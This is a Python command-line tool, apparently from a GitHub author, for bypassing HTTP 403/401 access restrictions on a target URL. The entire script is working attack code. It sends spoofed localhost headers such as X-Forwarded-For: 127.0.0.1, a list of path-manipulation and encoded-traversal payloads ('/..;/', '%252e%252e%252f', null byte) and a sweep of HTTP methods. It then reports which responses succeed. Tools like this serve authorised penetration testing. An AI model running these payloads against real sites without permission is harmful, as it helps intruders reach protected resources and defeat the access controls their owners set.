#!/usr/bin/env python3
import requests
import argparse
from colorama import Fore, Style, init
import urllib3

init(autoreset=True)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# Banner

def banner():
    print(f"{Fore.GREEN} Sneaking In {Style.RESET_ALL}")
    print(f"     {Fore.CYAN}- github.com/vigneshkovuri{Style.RESET_ALL}")


def print_status(response, payload_desc):
    code = response.status_code
    if str(code).startswith("2"):
        color = Fore.GREEN
    elif str(code).startswith("3"):
        color = Fore.YELLOW
    elif str(code).startswith("5"):
        color = Fore.CYAN
    else:
        color = Fore.RED
    print(f"{color}{code}{Style.RESET_ALL} <- {payload_desc}")

# Header-based bypass
def header_bypass(url):
    print(f"\n{Fore.CYAN}[+] HTTP Header Bypass{Style.RESET_ALL}")
    headers_list = {
        "X-Forwarded-For": "127.0.0.1",
        "X-Originating-IP": "127.0.0.1",
        "X-Host": "127.0.0.1",
        "X-Forwarded-Host": "127.0.0.1",
        "X-Remote-Addr": "127.0.0.1",
    }
    for hname, hval in headers_list.items():
        try:
            r = requests.get(
                url,
                headers={hname: hval, "User-Agent": "Mozilla/5.0"},
                verify=False,
                timeout=5
            )
            print_status(r, f"{hname}: {hval}")
        except Exception as e:
            print(f"{Fore.RED}[!] Error: {e}{Style.RESET_ALL}")

# Path manipulation bypass
def path_bypass(url):
    print(f"\n{Fore.CYAN}[+] Path Bypass Techniques{Style.RESET_ALL}")
    payloads = [
        "/",               # extra slash
        "//",              # double slash
        "/.",              # dot
        "/..;/",           # dot-dot semicolon
        "/%2e/",           # URL-encoded dot
        "%2f",             # encoded slash
        "%2e%2e%2f",       # ../ in encoded form
        "%252e%252e%252f", # double-encoded ../
        "%2e%2e/",         # encoded ../
        "%00",             # null byte
        ";",               # semicolon
        "?",               # query
        "#",               # fragment
    ]

    for p in payloads:
        test_url = url.rstrip("/") + "/" + p.lstrip("/")
        try:
            r = requests.get(test_url, headers={"User-Agent": "Mozilla/5.0"}, verify=False, timeout=5)
            print_status(r, test_url)
        except Exception as e:
            print(f"{Fore.RED}[!] Error: {e}{Style.RESET_ALL}")

# HTTP method bypass
def method_bypass(url):
    print(f"\n{Fore.CYAN}[+] HTTP Method Bypass{Style.RESET_ALL}")
    methods = ["GET", "POST", "PUT", "DELETE", "OPTIONS", "HEAD", "TRACE", "PATCH"]
    for m in methods:
        try:
            r = requests.request(m, url, headers={"User-Agent": "Mozilla/5.0"}, verify=False, timeout=5)
            print_status(r, f"Method: {m}")
        except Exception as e:
            print(f"{Fore.RED}[!] Error: {e}{Style.RESET_ALL}")


# Main
def main():
    parser = argparse.ArgumentParser(description="403/401 Bypass Testing Tool (Python)")
    parser.add_argument("-u", "--url", required=True, help="Target URL (e.g., https://example.com/secret)")
    args = parser.parse_args()

    banner()
    header_bypass(args.url)
    path_bypass(args.url)
    method_bypass(args.url)

if __name__ == "__main__":
    main()
